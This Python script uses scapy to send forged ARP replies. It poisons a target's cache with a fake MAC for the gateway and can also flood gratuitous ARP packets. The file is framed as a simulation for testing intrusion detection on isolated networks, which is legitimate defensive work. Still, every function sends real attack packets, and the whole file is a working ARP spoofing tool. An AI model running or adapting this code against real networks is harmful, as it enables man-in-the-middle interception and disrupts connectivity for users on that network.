"""
ARP Spoofing / MITM Attack Simulation
Simulates ARP cache poisoning for man-in-the-middle attacks
"""
from scapy.all import ARP, Ether, send, sendp
import time

def arp_spoof(target_ip, gateway_ip, attacker_mac="00:11:22:33:44:55"):
    """
    Simulate ARP spoofing attack
    
    Args:
        target_ip: Victim's IP address
        gateway_ip: Gateway/router IP
        attacker_mac: Attacker's MAC address
    """
    print("[*] Simulating ARP Spoofing Attack")
    print(f"[*] Target: {target_ip}")
    print(f"[*] Gateway: {gateway_ip}")
    print(f"[*] Attacker MAC: {attacker_mac}")
    
    # Create malicious ARP reply claiming to be the gateway
    arp_response = ARP(
        op=2,  # is-at (reply)
        psrc=gateway_ip,  # Claim to be the gateway
        hwsrc=attacker_mac,  # But with attacker's MAC
        pdst=target_ip
    )
    
    print("\n[*] Sending poisoned ARP replies...")
    for i in range(5):
        send(arp_response, verbose=0)
        print(f"  [+] Sent ARP reply {i+1}/5")
        time.sleep(1)
    
    # Send another set with different MAC to trigger detection
    print("\n[*] Changing MAC address (triggers detection)...")
    arp_response2 = ARP(
        op=2,
        psrc=gateway_ip,
        hwsrc="AA:BB:CC:DD:EE:FF",  # Different MAC for same IP
        pdst=target_ip
    )
    
    for i in range(3):
        send(arp_response2, verbose=0)
        print(f"  [+] Sent modified ARP reply {i+1}/3")
        time.sleep(1)
    
    print(f"\n[✓] ARP spoofing simulation completed")


def gratuitous_arp_flood(target_ip="192.168.1.1", count=10):
    """Send gratuitous ARP packets (unsolicited ARP replies)"""
    print(f"\n[*] Sending Gratuitous ARP Flood")
    
    for i in range(count):
        arp = ARP(
            op=2,
            psrc=target_ip,
            hwsrc=f"00:11:22:33:44:{i:02x}",
            pdst=target_ip
        )
        send(arp, verbose=0)
        time.sleep(0.2)
    
    print(f"[✓] Sent {count} gratuitous ARP packets")


def main():
    print("="*60)
    print("ARP SPOOFING / MITM ATTACK SIMULATION")
    print("="*60)
    
    print("\nWARNING: This simulates ARP cache poisoning")
    print("Only run on isolated test networks!")
    
    target = input("\nEnter target IP [192.168.1.100]: ").strip() or "192.168.1.100"
    gateway = input("Enter gateway IP [192.168.1.1]: ").strip() or "192.168.1.1"
    
    print("\nSelect attack type:")
    print("  [1] ARP Spoofing (MITM)")
    print("  [2] Gratuitous ARP Flood")
    print("  [3] Both")
    
    choice = input("Choice [1-3]: ").strip() or "1"
    
    if choice in ["1", "3"]:
        arp_spoof(target, gateway)
    
    if choice in ["2", "3"]:
        gratuitous_arp_flood(gateway)
    
    print("\n" + "="*60)
    print("SIMULATION COMPLETED - Check IDS for alerts")
    print("="*60)


if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print("\n\n[*] Simulation interrupted")
    except Exception as e:
        print(f"\n[!] Error: {e}")
